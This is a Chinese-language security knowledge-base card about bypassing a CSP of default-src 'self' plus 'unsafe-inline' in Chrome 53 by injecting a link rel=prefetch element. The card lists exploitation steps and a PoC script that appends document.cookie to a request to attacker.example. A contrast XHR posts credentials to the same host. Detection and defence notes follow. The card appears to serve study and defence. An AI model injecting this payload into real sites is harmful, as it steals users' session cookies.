---
id: web-generic-xss-csp-default-src-self-link-prefetch-cookie-exfil-chrome
title: CSP 写了 default-src 'self' 仍可绕：script-src 'unsafe-inline' 下内联脚本动态插入 <link rel="prefetch" href="//attacker/?+document.cookie">，Chrome 下 prefetch 预加载请求不受 default-src/connect-src 约束把 Cookie 带出
type: scenario
domain: web
path: web/generic/xss
technique: csp-default-src-self-link-prefetch-cookie-exfil-chrome
tags:
- xss
- csp
- csp-bypass
- link-prefetch
- cookie
- exfiltration
- chrome
- unsafe-inline
- web
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1534
  verified_at: '2026-12-22T15:04:33+08:00'
  notes: '已对照原文全文与 2 张截图核对：原文 CSP 确为 default-src self 加 script-src self unsafe-inline（图01 控制台报错明确引用 default-src self 作为回退、XHR 被拦；图02 日志平台收到 Chrome 53.0.2785.101 的 GET 带 csp=...，prefetch 发出），内联脚本动态插 link rel=prefetch 拼 document.cookie 的 PoC 与原文一致，Chrome-only 与旧文 CSRF 用法均有正文依据；作者名与站外链接未入卡。dedup 排除自身后唯一 likely_duplicate 为既有 CSP 缺 default-src 的 prefetch 卡（0.8898）：该卡前提是策略无 default-src 且走 javascript: 伪协议、正文边界称写了 default-src self 多被拦；本卡前提是 default-src self 存在时 Chrome 53 下 prefetch 仍发出并带出 cookie，触发条件/浏览器/载荷不同且补充修正旧卡边界，force 边界成立。未在浏览器实测。'
url: /docs/web/generic/xss/web-generic-xss-csp-default-src-self-link-prefetch-cookie-exfil-chrome/
draft: false
kb_aliases:
- CSP default-src self link prefetch bypass
- link prefetch 绕过 CSP 外带
- prefetch 不受 connect-src 限制
- CSP unsafe-inline prefetch cookie
- link rel=prefetch 外带 cookie
- prefetch 预加载 CSP 绕过
---

## 一句话结论

CSP 为 `default-src 'self'; script-src 'self' 'unsafe-inline';` 时，XHR 向外部域名发请求会被 CSP 拦（connect-src 回退 default-src），但只要内联脚本能执行，用 `document.createElement("link")` 设 `rel="prefetch"`、`href="//attacker/?"+document.cookie` 再 `document.head.appendChild`，Chrome 下这个预加载请求仍会发出（prefetch 不受 default-src/connect-src 约束），Cookie 随查询串到达攻击者——CSP 被绕过。

## 原理

- **CSP 策略**：`default-src 'self'; script-src 'self' 'unsafe-inline';`——内联脚本允许（unsafe-inline），但 connect-src 未写时回退到 default-src 'self'，向外部域名发请求会被拦。原文 Chrome 控制台：`Refused to connect to ... because it violates the following Content Security Policy directive: "default-src 'self'"`、`Uncaught SecurityError: Failed to execute 'open' on 'XMLHttpRequest': Refused to connect to ... because it violates the following Content Security Policy directive`。
- **prefetch 是资源提示**：`<link rel="prefetch">` 让浏览器对 href 发预加载 GET。原文（Chrome 53）中该请求不受 default-src/connect-src 约束：动态创建 link、设 rel=prefetch 与带 cookie 的 href、append 到 head，请求照常发出（原文日志平台收到带 `csp=...` 的 GET）。
- **与同源站内信思路对比**：常规做法是把数据发到同源某个能接收信息的地方（站内信等）；prefetch 通道直接出外网，不需要同源落点。
- **前提**：能执行内联脚本（unsafe-inline）；原文也提到该方式「只在 Chrome 下」——Firefox 当时会拦。
- **更早的用法**：`<link rel="prefetch" src="http://xxxx/submit.php?addadmin=123456">` 可构成 CSRF（link 标签能发请求），但单靠 link 盗不了 Cookie；配合 script 构造点才能把 document.cookie 拼进 href。
- **版本边界**：原文环境为 2016 年 Chrome 53（截图 UA 含 Chrome/53.0.2785.101）；后续浏览器/规范对 prefetch 的 CSP 处理（prefetch-src 草案等）有变化，需按目标浏览器版本实测。

## 触发条件

- 存在 XSS/HTML 注入且能执行内联 JS（CSP 含 `'unsafe-inline'`）；
- CSP 为 `default-src 'self'; script-src 'self' 'unsafe-inline';`（connect-src 受限但未限制 prefetch）；
- 目标浏览器（原文 Chrome 53）的 prefetch 请求不受 CSP 约束；
- `document.cookie` 可读（非 HttpOnly）、可出网。

## 利用步骤

1. 看响应头确认 CSP：`default-src 'self'; script-src 'self' 'unsafe-inline';`。
2. 注入内联脚本：创建 link，rel=prefetch，href 指向攻击者并拼上 `document.cookie`；append 到 head。
3. 等页面渲染后浏览器发出预加载请求；在接收端/日志平台看到 `?csp=...`（Cookie 内容）。
4. 对照：同样的数据用 XHR POST 到外域会被 CSP 拦截（原文截图里的控制台报错）。

## PoC

```html
<script>
document.cookie = "csp=" + escape("...") + ";";
var n0t = document.createElement("link");
n0t.setAttribute("rel", "prefetch");
n0t.setAttribute("href", "//attacker.example/?" + document.cookie);
document.head.appendChild(n0t);
</script>
```

对照（被 CSP 拦的 XHR）：

```js
var xml = new XMLHttpRequest();
xml.open('POST', 'http://attacker.example', true);
xml.setRequestHeader("Content-type","application/x-www-form-urlencoded");
xml.send('username='+user+'&password='+pass);
// → Refused to connect ... violates "default-src 'self'"
```

## 变体与关联

- 同 sink 前置卡：[[web-generic-xss-csp-missing-default-src-link-prefetch-cookie-exfil]]（CSP 缺 default-src 时用 prefetch + javascript: 外带）
- 同层：[[web-generic-xss-dns-prefetch-csp-cookie-dns-exfil]]、[[web-generic-xss-csp-navigation-location-meta-refresh-exfil]]
- 变体：`<link rel="prefetch" src="...">` 直接写死可构成 CSRF；若 prefetch 被拦，可试 dns-prefetch/preconnect/location 导航等（见关联卡）。

## 检测与防御

- 检测：CSP 含 `'unsafe-inline'`；页面脚本动态创建 rel=prefetch 的 link 且 href 为外域；出站请求带 cookie 查询串。
- 防御：`script-src` 去掉 `'unsafe-inline'`（用 nonce/hash）；补 `prefetch-src 'none'`（支持该指令的浏览器）并升级浏览器；Cookie 加 HttpOnly。
